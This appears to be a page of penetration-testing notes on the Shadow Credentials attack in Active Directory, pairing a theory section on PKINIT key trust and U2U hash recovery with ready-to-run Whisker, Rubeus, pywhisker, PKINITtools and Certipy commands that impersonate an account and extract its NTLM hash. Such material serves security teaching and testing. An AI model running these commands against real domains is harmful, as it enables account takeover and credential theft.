---
title: "Shadow Credentials"
order: 20
summary: "Write your own public key into a target's msDS-KeyCredentialLink and authenticate as them over PKINIT. No CA, no certificate chain."
tags: [kerberos, pkinit, shadow-credentials, acl-abuse, active-directory]
draft: false
---

## Theory

### Understanding the two authentication worlds

Before understanding Shadow Credentials you need to clearly understand the
difference between the two ways PKINIT can work in AD, because this is exactly
where the confusion with AD CS comes from.

#### Method 1: certificate trust (AD CS, PKI-based PKINIT)

Authentication works like this:

```
User has a certificate issued by the CA
Certificate contains user's public key
CA's signature makes it trusted

Authentication flow:
User -> DC: AS-REQ with data signed by certificate's private key
DC -> validates CA's signature on certificate
DC -> verifies user owns private key
DC -> looks at SAN in certificate -> issues TGT for that identity
```

The DC trusts the certificate **because the CA signed it**. The trust chain is:

```
CA private key signs certificate
  -> DC trusts CA (via Group Policy)
  -> DC trusts the certificate
  -> DC trusts whoever the certificate says
```

#### Method 2: key trust (msDS-KeyCredentialLink)

This is what Shadow Credentials abuses. No CA, no certificate.

```
User's public key is stored DIRECTLY in AD
in the msDS-KeyCredentialLink attribute of their account object

Authentication flow:
User -> DC: AS-REQ with data signed by their private key
DC -> looks up user's account in AD
DC -> reads public key directly from msDS-KeyCredentialLink
DC -> verifies the signed data using that raw public key
DC -> issues TGT for that account
```

The DC trusts the key **because it is stored directly in AD on that account's
object**. No CA needed. No certificate chain. Just raw public key
cryptography.

### The Shadow Credentials attack

The attack is conceptually simple:

```
Normal enrollment:
User's device generates key pair
Public key -> stored in user's msDS-KeyCredentialLink by the enrollment process

Shadow Credentials attack:
ATTACKER generates key pair
Attacker's public key -> written into TARGET's msDS-KeyCredentialLink
         |
DC sees attacker's public key in target's attribute
DC thinks: "this key belongs to target's device"
Attacker authenticates with their private key
DC verifies against the stored public key
DC issues TGT for the TARGET
Attacker has full access as the target
```

### Getting the NTLM hash

After adding the attacker key to the target's `msDS-KeyCredentialLink` and
getting a TGT as the target, you might also need the NTLM hash, for services
that do not support Kerberos or for Pass-the-Hash.

#### The problem

```
PKINIT gives you a TGT
TGT is encrypted with krbtgt's key -> you cannot decrypt it
Inside the TGT would be the NTLM hash (in the PAC)
But since you cannot decrypt the TGT -> you cannot get the hash
```

#### The solution

```
U2U TGS request (requesting a ticket from yourself to yourself):
Client -> KDC: "give me a TGS for MYSELF using MY OWN TGT as the service ticket"
KDC -> extracts session key from client's TGT
KDC -> issues TGS encrypted with that session key
Client CAN decrypt it (they have the session key from their own TGT)
NTLM hash is extracted
```

Inside this decryptable U2U TGS is a PAC containing:

```
PAC (Privilege Attribute Certificate):
|-- User's SID
|-- Group memberships
|-- Other authorization data
\-- NTLM_SUPPLEMENTAL_CREDENTIAL   <- the NTLM hash is here
```

### Full attack summary

```
Prerequisite: GenericWrite/GenericAll over target account
         |
Enumerate existing keys (optional):
Whisker.exe list /target:targetuser
         |
Add shadow credential:
Whisker.exe add /target:targetuser
  -> generates key pair
  -> writes public key to target's msDS-KeyCredentialLink
  -> outputs Rubeus command + certificate + password
         |
Authenticate as target using the shadow credential:
Rubeus.exe asktgt /user:targetuser /certificate:... /password:... /getcredentials /ptt
  -> PKINIT authentication
  -> DC reads msDS-KeyCredentialLink, finds your public key
  -> verifies your signed AS-REQ
  -> issues TGT for targetuser
  -> /getcredentials triggers U2U, extracts NTLM hash
         |
You now have:
  -> TGT for targetuser (valid Kerberos session)
  -> NTLM hash of targetuser (for Pass-the-Hash)
  -> full access as targetuser
         |
Cleanup:
Whisker.exe remove /target:targetuser /deviceid:<GUID>
```

## Commands

`GenericAll`, `GenericWrite` or `AddKeyCredentialLink` rights over the target
are needed to perform the attack.

### Windows

Display the value of the `msDS-KeyCredentialLink` attribute.

```powershell
.\Whisker.exe list /target:<TARGET>
```

Add the certificate.

```powershell
.\Whisker.exe add /target:<TARGET>
```

That generates a Rubeus command to request the TGT.

```powershell
.\Rubeus.exe asktgt /user:<TARGET> /certificate:<BASE64_PFX> /password:"<PFX_PASSWORD>" /domain:<DOMAIN> /dc:<DC_FQDN> /getcredentials /show /nowrap
```

`getcredentials` performs the U2U request to get the NTLM hash.

Pass the ticket.

```powershell
.\Rubeus.exe ptt /ticket:<TICKET>
```

Clean up afterwards.

```powershell
.\Whisker.exe remove /target:<TARGET> /deviceid:<GUID>
```

### Linux

Add the certificate.

```bash
python3 pywhisker.py -d <DOMAIN> -u <USER> -p <PASSWORD> --target <TARGET> --action add
```

Request the TGT, using the PKINITtools toolkit.

```bash
python3 gettgtpkinit.py -cert-pfx ../pywhisker/<NAME>.pfx -pfx-pass <PFX_PASSWORD> <DOMAIN>/<TARGET> x.ccache
```

> **Note:** the parameters come from the output of the previous command.

Extract the NTLM hash.

```bash
KRB5CCNAME=x.ccache python3 getnthash.py -key <AS_REP_KEY> <DOMAIN>/<TARGET>
```

Or do the whole chain automatically with Certipy: add key, request TGT,
extract hash, then clean up.

```bash
certipy-ad shadow auto -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET>' -dc-ip '<DC_IP>'
```
